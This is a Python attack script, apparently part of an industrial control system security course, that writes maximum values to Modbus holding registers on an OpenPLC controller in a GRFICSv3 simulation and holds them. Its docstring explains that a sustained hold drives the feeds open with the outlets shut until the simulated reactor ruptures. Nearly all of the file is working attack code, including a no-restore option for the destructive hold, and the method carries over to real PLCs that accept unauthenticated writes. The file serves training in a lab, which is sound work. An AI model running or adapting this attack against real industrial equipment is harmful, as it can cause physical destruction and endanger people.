#!/usr/bin/env python3
"""
max_all_setpoints.py - Sustained setpoint-max attack (data-only).

Slams HR 1024-1028 to 65535 in one FC16 write, then holds and monitors.
The write WORKS: HR 1025-1028 are %MW and the value sticks; HR 1024 is
%QW and the PLC recomputes it every scan, so that one reverts (the
monitor prints HR1024= so you watch it bounce).

Duration is what changes the outcome (verified in this lab):
  - Default run (--duration 30, then auto-restore): after 30s the
    process still looks in-envelope and the script puts the originals
    back. It looks survivable. That is latency, not safety.
  - Sustained (--no-restore, left running for HOURS on a FRESH sim):
    the held max setpoints leave the controller driving both feeds
    wide open with the purge and product valves shut. Feed in, nothing
    out: pressure climbs slowly to full scale and the GRFICSv3 reactor
    RUPTURES. Verified the hard way. (We report the observed register
    state, not the sim's internal chemistry.)

The lesson: a single data write is bounded by TIME, not impossibility.
A patient attacker who HOLDS the writes needs no logic modification.
Modifying the control logic (the Stuxnet/Triton class) is a *faster*
way past, not the only one — covered separately.

WARNING — read before running:
  - Run ONLY in your own GRFICSv3 lab. Never against real equipment.
  - DESTRUCTIVE when sustained. --no-restore left for hours ruptures
    the sim; repeated heavy testing also degrades it. Recovery is NOT
    a register restore — you must re-initialize:
        docker compose restart simulation
    (and restart the OpenPLC runtime if it is wedged).

Usage:
    python3 max_all_setpoints.py                 # 30s then restore
    python3 max_all_setpoints.py --duration 30 --value 65535
    python3 max_all_setpoints.py --no-restore    # held — destructive over hours
"""
import argparse
import sys
import time

from pymodbus.client import ModbusTcpClient

PLC_IP = "192.168.95.2"
PORT = 502
FULL_SCALE = 65535

BASE_REG = 1024          # HR 1024-1028, contiguous
N_REGS = 5
QW_REG = 1024            # %QW — write won't stick (Part 13d)

MONITOR_REGS = {
    106: ("valve_pos", 100, "%"),
    108: ("pressure", 3200, "kPa"),
    109: ("level", 100, "%"),
}


def eng(raw: int, scale: float) -> float:
    return (raw / FULL_SCALE) * scale


def monitor_str(client) -> str:
    parts = []
    for addr, (name, scale, _u) in MONITOR_REGS.items():
        ir = client.read_input_registers(address=addr, count=1, slave=1)
        if not ir.isError():
            parts.append(f"{name}={eng(ir.registers[0], scale):.1f}")
    return "  ".join(parts)


def main():
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default=PLC_IP, help="PLC IP")
    ap.add_argument("--value", type=int, default=FULL_SCALE,
                    help="Value to slam into every register (default 65535)")
    ap.add_argument("--duration", type=int, default=30,
                    help="Seconds to hold + monitor (default 30)")
    ap.add_argument("--no-restore", action="store_true",
                    help="Do NOT restore originals (leave it slammed)")
    args = ap.parse_args()

    value = max(0, min(args.value, FULL_SCALE))

    client = ModbusTcpClient(args.target, port=PORT, timeout=2)
    if not client.connect():
        print(f"[!] Cannot connect to {args.target}:{PORT}")
        return 1

    print("[*] DESTRUCTIVE lab test — slamming HR 1024-1028. Lab only.")
    rr = client.read_holding_registers(address=BASE_REG, count=N_REGS,
                                       slave=1)
    if rr.isError():
        print(f"[!] Cannot read HR {BASE_REG}-{BASE_REG + N_REGS - 1}: {rr}")
        client.close()
        return 1
    originals = list(rr.registers)
    print("[+] Saved originals:")
    for i, v in enumerate(originals):
        reg = BASE_REG + i
        tag = " (%QW — write will revert)" if reg == QW_REG else " (%MW)"
        print(f"      HR {reg} = {v}{tag}")

    print(f"\n[+] BASELINE: {monitor_str(client)}")

    ts = time.strftime("%H:%M:%S")
    print(f"\n[!] SLAM at {ts}: HR {BASE_REG}-{BASE_REG + N_REGS - 1} "
          f"<- {value} (one FC16 write)")
    client.write_registers(address=BASE_REG, values=[value] * N_REGS,
                           slave=1)

    print(f"\n[+] Holding {args.duration}s — HR1024 reverts (%QW), "
          f"HR1025-28 stick (%MW). A short hold looks survivable; a "
          f"sustained one (hours) ruptures the reactor.\n")
    for i in range(args.duration):
        time.sleep(1)
        rb = client.read_holding_registers(address=BASE_REG, count=N_REGS,
                                            slave=1)
        regs = rb.registers if not rb.isError() else [-1] * N_REGS
        # Show HR1024 (reverts) vs HR1025-1028 (stick) + process state
        print(f"    T+{i + 1:>2}s  HR1024={regs[0]:<6} "
              f"HR1025-28={regs[1:]}  {monitor_str(client)}")

    if args.no_restore:
        print("\n[!] --no-restore: registers left slammed and NOT restored. "
              "Held for hours on a fresh sim this RUPTURES the reactor — "
              "this is destructive, not a demo.")
    else:
        ts = time.strftime("%H:%M:%S")
        print(f"\n[+] RESTORING originals at {ts}...")
        client.write_registers(address=BASE_REG, values=originals, slave=1)
        chk = client.read_holding_registers(address=BASE_REG, count=N_REGS,
                                             slave=1)
        print(f"    HR {BASE_REG}-{BASE_REG + N_REGS - 1} now: "
              f"{chk.registers if not chk.isError() else 'read error'}")

    client.close()
    print("\n[+] Takeaway: a single short write is bounded by TIME, not")
    print("    impossibility. Sustained (--no-restore, held for hours) the")
    print("    same write ruptures the sim — patience, no logic mod needed.")
    print("    Recovery is NOT a register restore. Re-initialize:")
    print("      docker compose restart simulation")
    print("      (+ restart the OpenPLC runtime if it is wedged)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
